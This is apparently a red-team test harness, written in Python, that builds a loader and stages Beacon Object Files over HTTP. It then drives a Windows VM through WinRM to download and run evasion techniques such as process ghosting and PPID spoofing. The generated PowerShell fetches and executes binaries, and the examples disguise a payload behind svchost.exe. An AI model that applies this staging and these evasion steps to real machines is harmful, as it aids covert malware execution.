#!/usr/bin/env python3
"""bof-detonate.py — repeatable runtime test harness for the Sprint 3 COFF BOFs.

Builds the throwaway `cmd/ghostrunner` loader for windows/amd64, stages it (plus
the BOF object and any blob-file arguments) over a local HTTP server, then drives
a Windows detonation VM over WinRM to download and execute the BOF against the
in-tree COFF loader — printing BeaconPrintf output and the loader result.

This replaces the ad-hoc /tmp/*_run.py drivers used during Sprint 3 bring-up so
the ghosting / ppid / argv-scrub / sideload runtime tests can be re-run with one
command (e.g. once a native-x64 host is available for the ghosting fallback).

Usage:
    scripts/test/bof-detonate.py <bof.coff.x64.o> [i:N | s:string | f:localpath ...]

Argument types (packed by ghostrunner via bof.PackArgs, Beacon data order):
    i:<int>       int32   (raw little-endian — matches BeaconDataInt)
    s:<string>    string  (4-byte length-prefixed + NUL — BeaconDataExtract)
    f:<localpath> blob    the LOCAL file is staged to the VM; the runner reads it
                          there and passes its bytes as a length-prefixed blob

Configuration (environment only — secrets never on argv or in logs):
    DET_HOST        Windows VM address              (default 192.168.64.4)
    DET_USER        WinRM user                      (default tdc)
    DET_PASS        WinRM password                  (REQUIRED; read from env)
    DET_HTTP_HOST   address the VM uses to reach us (default 192.168.64.1)
    DET_HTTP_PORT   local HTTP stage port           (default 8799)
    DET_REMOTE_DIR  staging dir on the VM           (default C:\\Windows\\Temp\\bofstage)

Examples:
    # ppid-spoof: spoof parent PID 8260, run "cmd /c ...", show window flag 0
    DET_PASS=... scripts/test/bof-detonate.py bof-src/ppid/ppid-spoof.coff.x64.o \\
        i:8260 s:'cmd.exe /c echo hi > C:\\Windows\\Temp\\marker.txt' i:0

    # ghosting: NT path, cover image path, payload PE (staged from local disk)
    DET_PASS=... scripts/test/bof-detonate.py bof-src/ghosting/ghosting.coff.x64.o \\
        s:'\\??\\C:\\Users\\Public\\~df1a.tmp' \\
        s:'C:\\Windows\\System32\\svchost.exe' f:/tmp/payload.exe
"""
import os
import posixpath
import subprocess
import sys
import time

REPO = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))


def die(msg):
    print(f"[!] {msg}", file=sys.stderr)
    sys.exit(1)


def main():
    if len(sys.argv) < 2:
        die("usage: bof-detonate.py <bof.coff.x64.o> [i:N|s:str|f:path ...]")

    bof_path = sys.argv[1]
    if not os.path.isfile(bof_path):
        die(f"BOF object not found: {bof_path}")

    host = os.environ.get("DET_HOST", "192.168.64.4")
    user = os.environ.get("DET_USER", "tdc")
    passwd = os.environ.get("DET_PASS")
    if not passwd:
        die("DET_PASS is required (WinRM password; read from env, never argv)")
    http_host = os.environ.get("DET_HTTP_HOST", "192.168.64.1")
    http_port = int(os.environ.get("DET_HTTP_PORT", "8799"))
    remote_dir = os.environ.get("DET_REMOTE_DIR", r"C:\Windows\Temp\bofstage")

    try:
        import winrm  # pip install pywinrm
    except ImportError:
        die("pywinrm not installed: pip3 install pywinrm")

    stage = os.path.join("/tmp", "bof-stage")
    os.makedirs(stage, exist_ok=True)

    # 1) Build the throwaway loader for windows/amd64 and stage it + the BOF.
    print("[*] building ghostrunner (windows/amd64)…")
    runner = os.path.join(stage, "ghostrunner.exe")
    env = dict(os.environ, GOOS="windows", GOARCH="amd64")
    r = subprocess.run(["go", "build", "-o", runner, "./cmd/ghostrunner"],
                       cwd=REPO, env=env)
    if r.returncode != 0:
        die("go build ./cmd/ghostrunner failed")

    bof_name = os.path.basename(bof_path)
    subprocess.run(["/bin/cp", "-f", bof_path, os.path.join(stage, bof_name)], check=True)

    # 2) Translate args; stage any f: blob files and rewrite to their remote path.
    staged = {"ghostrunner.exe", bof_name}
    remote_args = []
    for a in sys.argv[2:]:
        if a.startswith("f:"):
            local = a[2:]
            if not os.path.isfile(local):
                die(f"blob file not found: {local}")
            name = os.path.basename(local)
            subprocess.run(["/bin/cp", "-f", local, os.path.join(stage, name)], check=True)
            staged.add(name)
            remote_args.append("f:" + remote_dir + "\\" + name)
        else:
            remote_args.append(a)

    # 3) Serve the stage dir locally for the VM to pull from.
    print(f"[*] serving {stage} on {http_host}:{http_port} …")
    srv = subprocess.Popen(
        ["python3", "-m", "http.server", str(http_port), "--bind", "0.0.0.0",
         "--directory", stage],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    try:
        time.sleep(1.0)

        # 4) Build the remote PowerShell: mkdir, download each staged file, run.
        base = f"http://{http_host}:{http_port}/"
        dl = "\n".join(
            f"Invoke-WebRequest '{base}{posixpath.basename(f)}' "
            f"-OutFile \"$d\\{f}\" -UseBasicParsing"
            for f in sorted(staged))
        quoted = " ".join('"' + a.replace('"', '`"') + '"' for a in remote_args)
        ps = f'''
$ErrorActionPreference = 'Stop'
$ProgressPreference = 'SilentlyContinue'
$d = '{remote_dir}'
New-Item -ItemType Directory -Force -Path $d | Out-Null
{dl}
$out = & "$d\\ghostrunner.exe" "$d\\{bof_name}" {quoted} 2>&1
$out | Out-String
'''
        print(f"[*] detonating {bof_name} on {host} (user {user}) …\n")
        session = winrm.Session(host, auth=(user, passwd),
                                transport="ntlm", server_cert_validation="ignore")
        res = session.run_ps(ps)
        sys.stdout.write(res.std_out.decode(errors="replace"))
        err = res.std_err.decode(errors="replace").strip()
        if err:
            print("\n[stderr]\n" + err, file=sys.stderr)
        sys.exit(res.status_code)
    finally:
        srv.terminate()


if __name__ == "__main__":
    main()
